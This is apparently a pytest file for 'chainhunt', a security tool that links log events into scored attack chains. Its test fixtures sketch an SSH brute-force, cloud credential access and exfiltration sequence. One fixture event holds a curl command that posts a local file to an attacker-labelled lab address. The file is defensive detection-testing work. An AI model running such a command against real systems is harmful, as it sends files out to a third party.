from __future__ import annotations

from datetime import datetime, timedelta, timezone

from chainhunt.baseline import Baseline
from chainhunt.correlate import Settings, entities, hunt, link, select_signals
from chainhunt.model import Event, Signal

T0 = datetime(2026, 12, 17, 5, 0, tzinfo=timezone.utc)


def ev(minute: float, host: str, action: str, *, src=None, dst=None, who=None, source="auth", level=0, key=None, rule=None) -> Event:
    t = T0 + timedelta(minutes=minute)
    return Event(event_id=str(minute), ts=t, seen=t, source=source, host=host, principal=who, src_ip=src, dst_ip=dst,
                 action=action, obj="", raw_source="test", key=key or f"{source}|{host}|{action}", rule_id=rule,
                 rule_level=level)


def sig(e: Event) -> Signal:
    return Signal(e, 4.0, ["test"])


def test_internal_ip_becomes_host_entity(inv):
    e = ev(0, "lab-app", "ssh:failed", src="10.20.20.138")
    assert entities(e, inv) == {"host:lab-app", "host:lab-data"}


def test_shared_entity_within_window_links(inv):
    a = sig(ev(0, "lab-app", "ssh:failed", src="10.20.20.138"))
    b = sig(ev(5, "lab-data", "db:statement", src="10.20.10.16"))  # 5 min later, shares lab-app/lab-data
    groups = link([a, b], inv, Settings())
    assert len(groups) == 1


def test_gap_longer_than_window_splits(inv):
    a = sig(ev(0, "lab-app", "ssh:failed"))
    b = sig(ev(30, "lab-app", "ssh:failed"))
    assert len(link([a, b], inv, Settings(window=timedelta(minutes=10)))) == 2


def test_no_shared_entity_splits(inv):
    a = sig(ev(0, "lab-app", "x"))
    b = sig(ev(1, "lab-wazuh", "y"))
    assert len(link([a, b], inv, Settings())) == 2


def test_chain_links_transitively(inv):
    # cloud API call by the app's role -> app host -> attacker host
    a = sig(ev(0, "aws", "aws:ListUsers", who="role:lab-server", source="cloudtrail"))
    b = sig(ev(2, "lab-app", "aws:GetParameter", who="role:lab-server", source="cloudtrail"))
    c = sig(ev(4, "lab-app", "exec:curl", dst="10.20.20.138", source="auditd"))
    assert len(link([a, b, c], inv, Settings())) == 1


def test_signals_rare_or_alerted():
    base = Baseline(hours=1.0)
    common = ev(0, "lab-app", "pam:cron", key="common")
    base.keys["common"] = 500
    base.per_source["auth"] = 1000
    rare = ev(1, "lab-app", "ssh:failed", key="new")
    alert = ev(2, "lab-app", "pam:cron", key="common", level=10, rule="5763")
    out = select_signals([common, rare, alert], base, Settings())
    assert [s.event.event_id for s in out] == [rare.event_id, alert.event_id]
    assert "never seen in baseline" in out[0].reasons


def test_automation_rarity_ignored():
    base = Baseline(hours=1.0)
    base.per_source["auditd"] = 10000
    e = Event(event_id="1", ts=T0, seen=T0, source="auditd", host="lab-app", principal=None, src_ip=None, dst_ip=None,
              action="exec:wazuh-modulesd", obj="", raw_source="t", key="new", tags=("automation",))
    assert select_signals([e], base, Settings()) == []


def test_multi_stage_multi_source_scores_higher(inv):
    base = Baseline(hours=1.0)
    attack = [
        ev(0, "lab-app", "ssh:failed", src="10.20.20.138", level=10, rule="5763"),
        ev(1, "lab-app", "ssh:accepted", src="10.20.20.138", level=7, rule="40112"),
        Event("x", T0 + timedelta(minutes=2), T0, "auditd", "lab-app", "lab-app/deploy", None, "10.20.20.138",
              "exec:curl", "curl --data-binary @/tmp/x http://10.20.20.138:8080", "t", "k1", (), "100121", 12),
    ]
    noise = [ev(0, "lab-wazuh", "pam:cron", source="auth", key="n1", level=8, rule="9999")]  # lone alert
    _, chains = hunt(attack + noise, base, inv, Settings())
    top = chains[0]
    assert len(top.signals) == 3
    assert {"credential-access", "exfiltration"} <= set(top.tactics)
    assert top.score > chains[1].score
